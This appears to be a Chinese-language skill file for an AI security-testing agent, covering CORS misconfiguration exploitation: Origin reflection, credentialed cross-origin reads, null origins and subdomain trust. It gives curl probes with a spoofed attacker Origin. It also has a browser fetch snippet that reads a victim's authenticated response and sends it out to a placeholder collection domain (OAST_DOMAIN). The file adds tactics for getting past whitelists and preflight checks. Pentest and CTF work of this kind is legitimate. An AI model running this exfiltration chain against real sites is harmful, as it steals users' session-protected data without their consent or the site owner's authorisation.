---
name: rift-cors
description: CORS 与跨域信任：Origin 反射、凭据跨域、null 源与子域信任。接口返回 Access-Control-* 头，或前端跨域调用带 Cookie 的接口时。不用：XSS（无跨域头时）、CSRF。
metadata:
  author: wzzbl
  parent: rift-web
  tags: [rift, leaf, rift-web]
  keys: ["CORS", "跨域", "Origin", "ACAO", "凭据"]
---

# rift-cors · CORS 与跨域信任

Origin 反射、凭据跨域、null 源与子域信任。

**父技能**：`rift-web`　｜　**关键词**：CORS、跨域、Origin、ACAO、凭据

## 作业四步

1. **定位** —— 先看响应头：ACAO 是否反射 Origin、是否带 ACAC=true。
2. **最小动作** —— 换 Origin 测反射与 null；带 Cookie 发一次，看能否读响应体。
3. **判定** —— 交请求头组合、响应头、从攻击者源读取到的数据、影响范围。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 响应头 | 含义 | 下一步 |
| --- | --- | --- |
| `ACAO: *` + 无凭据 | 任意源可读公开数据 | 看是否有敏感字段 |
| `ACAO` 反射 Origin | 任意源可读 | 带 Cookie 复测 |
| `ACAO` 反射 + `ACAC: true` | 任意源可带凭据读 | 高价值，构造读取 |
| `ACAO: null` + `ACAC: true` | sandbox iframe / data: 可读 | 低门槛利用 |
| 固定白名单 | 只信任特定域 | 找子域/XSS/开放重定向 |
| 无 ACAO | 浏览器默认禁止 | 转 CSRF/XSS |

## 最小可执行串

```bash
# 换 Origin 看是否反射
curl -sS -D - -o /dev/null 'https://TARGET/ENDPOINT' -H 'Origin: https://EVIL.tld' | grep -i 'access-control'

# 带 Cookie 读响应体
curl -sS 'https://TARGET/ENDPOINT' \
  -H 'Origin: https://EVIL.tld' \
  -H 'Cookie: SESSION=...' -D - | head -20
```

浏览器侧验证：在攻击者源页面执行

```js
fetch('https://TARGET/ENDPOINT', {credentials:'include'})
  .then(r => r.text()).then(t => fetch('https://OAST_DOMAIN/?d='+encodeURIComponent(t)))
```

## 判据

- `hit`：`ACAO` 反射攻击者源 **且** `ACAC: true`，且能读到带凭据的敏感响应
- 只反射但 `ACAC` 缺失：只能读公开数据，按数据敏感度定级
- 假点：`Vary: Origin` 缓存导致第三源拿不到；响应里没有敏感数据
- 预检：复杂请求要 `OPTIONS` 也返回正确头，才在浏览器生效

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 固定白名单 | 找白名单域上的 XSS/开放重定向/子域接管 |
| 只有 `*` | 看数据是否公开；找带凭据的接口 |
| 预检失败 | 换简单请求（GET/表单）绕预检 |
| 有 `Vary: Origin` | 直接请求，不依赖缓存 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `TARGET` | 目标地址或主机（fixture） |
| `ENDPOINT` | 接口路径 |
| `HEADER` | 关键请求头 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/config.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
